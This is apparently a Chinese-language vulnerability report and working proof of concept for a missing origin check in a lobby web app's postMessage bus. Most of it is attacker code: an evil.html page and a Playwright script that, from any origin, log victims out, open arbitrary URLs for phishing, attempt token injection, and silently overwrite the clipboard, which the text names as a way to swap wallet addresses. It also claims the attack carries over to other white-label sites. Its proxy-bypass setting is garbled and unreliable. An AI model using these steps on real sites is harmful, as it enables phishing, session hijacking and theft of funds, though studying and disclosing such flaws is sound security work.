# 大厅 SPA 全局 postMessage 总线无 origin 校验（onBroadcast → yS 事件总线 + EVENT_CUSTOMIZE_COPY 剪贴板）

> 本条目覆盖两个共用同一全局监听入口的原语：
> - A. `onBroadcast` 总线（跨源派发任意站内事件）
> - B. 白名单分支 `EVENT_CUSTOMIZE_COPY`（跨源覆盖剪贴板，**不需要 eventType 字段**）

## 1. 漏洞点（静态）

目标大厅 SPA 的 theme-0 启动包（`/assets/theme-0/chunk-closure-startup.<hash>.js`）里：

```js
let e = e => {
  let r = /* 解析 e.data，字符串则 JSON.parse */;
  if (i.includes(r.type)) {        // ← 白名单分支，只按 type 匹配
    /* EVENT_CUSTOMIZE_COPY 走这里：隐藏 textarea + document.execCommand('copy') */
  }
  if (r.eventType === `onBroadcast`) {
    yS(r.type).emit(r.payload);   // ← 先执行应用内事件处理器
    return;                        // ← 没有任何 e.origin 校验
  }
  ...
};
window.addEventListener(`message`, e);
```

对照：同文件内 lobbyPwa 的监听器是 `if (o.has(e.origin))`（白名单），说明开发者在别处知道要做校验，唯独全局总线漏了。

判据：`grep -o "onBroadcast" chunk-closure-startup*.js`、`grep -o "yS(r.type).emit"`、`grep -o "EVENT_CUSTOMIZE_COPY"`，并确认函数内无 `origin` 比较；同时 `curl -sI https://<TARGET>/home/claim` 无 `Content-Security-Policy`、无 `X-Frame-Options`、无 `Cross-Origin-Opener-Policy`（有 COOP=same-origin 时 window.open 拿不到 opener，改用 iframe + contentWindow.postMessage）。

## 2. 前置条件

- 受害者浏览器只需打开验证者页面（无需登录、无需点击）。
- 验证页 `window.open('https://<TARGET>/home/claim')` 或 iframe 引入任意大厅页；大厅 SPA 启动即挂该监听器（等 8–12s 让 chunk 全部执行完）。
- 目标页无 COOP / 无 popup 拦截（headless 加 `--disable-popup-blocking`；真实浏览器需一次用户交互，或用 iframe）。
- 剪贴板原语用**独立窗口**（popup）；实测 iframe 形态下 execCommand 返回 true 但顶层页读回剪贴板未变。

## 3. 验证页（evil.html，放任意源）

```html
<!doctype html><meta charset="utf-8"><title>attacker</title>
<script>
window.__w = null;
window.__open = () => (window.__w = window.open('https://<TARGET>/home/claim','tgt','width=1200,height=800'), !!window.__w);
window.__fire = (type, payload) => {
  try { window.__w.postMessage({eventType:'onBroadcast', type, payload}, '*'); return 'ok'; }
  catch (e) { return String(e); }
};
window.__copy = (value) => {
  try { window.__w.postMessage({type:'EVENT_CUSTOMIZE_COPY', payload:{value}}, '*'); return 'ok'; }
  catch (e) { return String(e); }
};
</script>
```

data 传对象即可；若目标实现只吃字符串，改 `JSON.stringify({...})`（两种都试一次，开销极小）。

## 4. 验证脚本（Playwright，python）

```python
import json, threading, time, http.server, os, urllib.parse
from playwright.sync_api import sync_playwright

BASE = '.'          # evil.html 所在目录
TARGET = 'https://<TARGET>/home/claim'
class H(http.server.SimpleHTTPRequestHandler):
    def __init__(self,*a,**k): super().__init__(*a, directory=BASE, **k)
    def log_message(self,*a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1',18080), H)
threading.Thread(target=srv.serve_forever, daemon=True).start()

pu = urllib.parse.urlparse(os.environ.get('HTTP_PROXY',''))
proxy = {'server': f'http://{pu.hostname}:{pu.port}', 'validate control': '127.0.0.1,localhost'} if pu.hostname else None
if proxy and pu.username: proxy.update(username=pu.username, password=pu.password)

# 在目标页注入：记录收到的 message（origin）与 window.open 实参
INIT = r"""(()=>{
  window.__msgs=[]; window.__opens=[];
  const oa=window.addEventListener;
  window.addEventListener=function(t,f,opt){
    if(t==='message'){ const w=function(e){try{window.__msgs.push({origin:e.origin,data:String(e.data).slice(0,300)})}catch(_){}
      return f.apply(this,arguments)}; return oa.call(this,t,w,opt) }
    return oa.call(this,t,f,opt) };
  const ow=window.open; window.open=function(u){try{window.__opens.push(String(u))}catch(_){}
    return ow.apply(window,arguments)};
})()"""

out={}
with sync_playwright() as p:
    br = p.chromium.launch(executable_path='/usr/local/bin/chromium', headless=True,
        chromium_sandbox=False, proxy=proxy,
        args=['--no-sandbox','--disable-popup-blocking','--disable-dev-shm-usage'])
    ctx = br.new_context(viewport={'width':1280,'height':800}, ignore_https_errors=True)
    ctx.add_init_script(INIT)
    atk = ctx.new_page(); atk.goto('http://127.0.0.1:18080/evil.html', wait_until='domcontentloaded')
    with ctx.expect_page(timeout=30000) as pi: atk.evaluate("()=>window.__open()")
    tgt = pi.value; tgt.wait_for_load_state('domcontentloaded', timeout=45000)
    time.sleep(12)                       # 等 SPA 启动包把监听器挂上

    snap = lambda: tgt.evaluate("""()=>{let o={};for(let i=0;i<localStorage.length;i++){
        let k=localStorage.key(i); o[k]=String(localStorage.getItem(k)).slice(0,300)} return o}""")
    before = snap(); out['before'] = before

    # ① 跨源清登录态
    atk.evaluate("()=>window.__fire('LOGOUT_MULTI_TABS',{})"); time.sleep(3)
    after = snap(); out['after_logout'] = after
    out['logout_hit'] = (json.dumps(before) != json.dumps(after))

    # ② 经总线驱动 window.open（可指向站外钓鱼域）
    atk.evaluate("()=>window.__fire('openUrlByIframe',{type:'openUrlByIframe',url:'https://<TARGET>/robots.txt?probe=1'})")
    time.sleep(4)
    out['opens'] = tgt.evaluate("()=>window.__opens")

    # ③ 完整事件清单（逐个试，未注册名字会抛错，正常）
    for t, pl in [('SITE_MAINTAIN',{}), ('RESPONSE_ERROR_DIALOG',{'message':'PM_PROBE_1'}),
                  ('UPDATE_TOKEN_BY_RES',{'token':'PROBE_T','newjwt':'PROBE_J'})]:
        atk.evaluate("([t,pl])=>window.__fire(t,pl)", [t,pl]); time.sleep(2)
    out['msgs'] = tgt.evaluate("()=>window.__msgs")
    out['after_all'] = snap()
    br.close()
print(json.dumps(out, indent=1, ensure_ascii=False))
srv.shutdown()
```

## 5. 判据（必须看到现象才算成立）

1. `out['msgs']` 里出现 `{"origin":"http://127.0.0.1:18080","data":"{\"eventType\":\"onBroadcast\",...}"}` —— 证明跨源消息没被拦。
2. `web__lobby__persisted__user`（键名随版本可能变）从含 `userInfos` 变成 `{"userInfos":null,...}` —— 应用处理器真的执行了。
3. `out['opens']` 出现 `https://<TARGET>/robots.txt?probe=1` —— 站内逻辑被驱动，可换成任意站外 URL（钓鱼/下跳）。
4. 阴性对照：发一个未注册 type（如 `NOT_A_REAL_EVENT_XYZ`），应在 `yS(type).emit` 处抛错而无状态变化；若它也能改状态，说明还有别的分发层，重新读 chunk。

## 6. UPDATE_TOKEN_BY_RES（潜在，未账号实测）

静态确认该事件在 bus 注册表中，payload 形如 `{token, newjwt}`，存在 `tokenInfos` 时会把 `session_key` / `jwt_token` 写回持久层——若属实即跨源会话固定（directed session fixation）。验证需：受害者已有登录态 + 验证者自持一个有效账号 token，打完后目标页刷新仍为验证者身份（对账：读用户中心接口返回 uid 与 token 一致）。未做，不许写成实锤。

## 7. 失败常见原因

- **popup 被拦**：真实浏览器需一次用户交互；headless 加 `--disable-popup-blocking`。COOP=same-origin 时 opener 为 null → 换 iframe + `iframe.contentWindow.postMessage(...,'*')`（先确认无 X-Frame-Options/CSP frame-ancestors）。
- **发早了**：SPA 启动包未执行完，监听器还没挂。等 10s 以上，或轮询 localStorage 出现 persisted 键再发。
- **data 形态不对**：对象 / JSON 字符串各试一次。
- **事件名不存在**：`yS(type)` 返回 undefined，`.emit` 直接抛错，控制台可见。名字从 chunk 里 grep 注册表（`yS.register` / `on(` / 事件常量）获取。
- **看到 origin 校验就判否**：注意分支顺序——本项目是把 emit 写在 origin 校验之前，且校验分支直接 return；只看文件里出现过 `origin` 会误判为安全。
- **走代理访问**：本地有 HTTP 代理时 Playwright 需 `--validate control=127.0.0.1`，否则验证页 18080 也会走代理，`expect_page` 拿不到句柄。

## 8. 白名单分支：EVENT_CUSTOMIZE_COPY 跨源静默覆盖剪贴板（2026-11-10 实测）

### 8.1 触发形态（关键：不带 eventType）
```js
w.postMessage({ type: 'EVENT_CUSTOMIZE_COPY', payload: { value: 'ARTEX_CLIP_ACTIONS' } }, '*');
```
`EVENT_CUSTOMIZE_COPY` 在 `i = [...].includes(r.type)` 白名单里，只按 `type` 匹配；写了 `eventType` 会走另一条总线分支，别因此误判。

### 8.2 处理器路径
匹配后无条件调用 `DO(payload.value)`；`DO` 的实现是 `optimized-chunk-1.*.js` 里的 ClipboardJSCopy：创建隐藏 textarea → 填入 value → `document.execCommand('copy')`。**不是** `navigator.clipboard.writeText`，因此不需要剪贴板写权限。

### 8.3 复现与判据（Playwright）
```python
# 受害页：window.open('https://<TARGET>/home/software-recommend?recommendId=0')
# 先写基线并读回
tgt.evaluate("()=>navigator.clipboard.writeText('CLIP_CLEAN')")
# 攻击页跨源发送
atk.evaluate("()=>window.__w.postMessage({type:'EVENT_CUSTOMIZE_COPY',payload:{value:'CLIP_ACTIONS'}},'*')")
# 受害页读回
tgt.evaluate("()=>navigator.clipboard.readText()")   # 期望 'CLIP_ACTIONS'
```
阳性判据（三条同时成立）：
1. 目标页内 `document.execCommand('copy')` 返回 `true`（注入包装记录 `{c:'copy',r:true}`）；
2. 目标页 DOM 出现填入 value 的隐藏 textarea；
3. `navigator.clipboard.readText()` 从基线值变为 payload 值。

### 8.4 两个必须做的对照
- **权限对照**：在只授予 `clipboard-read`、`clipboard-write` 被拒（`writeText` 抛 `NotAllowedError`）的上下文里重放，仍应覆盖成功 —— 证明走 legacy execCommand 路径。
- **形态对照**：iframe 形态下 execCommand 可能返回 true 但顶层页读回剪贴板不变（未实际写入）；剪贴板原语需 **window.open 独立窗口**。另发一个未白名单的 type，应无任何记录（证明不是全量广播）。

## 9. 边界

- 剪贴板覆盖可把用户复制的收款地址/钱包地址/账号替换为攻击者文本（典型剪贴板劫持），用户无感知、目标页无需任何操作。
- 本条目实测站点 `UPDATE_TOKEN_BY_RES` 未写入 localStorage（潜在未成立），不要照搬同模板其它站的会话固定结论，必须逐站复验。
- 组件为 WG-lobby 同系（Qtyl/多白标）时，同一 chunk hash `f5gver4-` 的站点可先按本节复现；不同构建仍须重新核对 chunk。
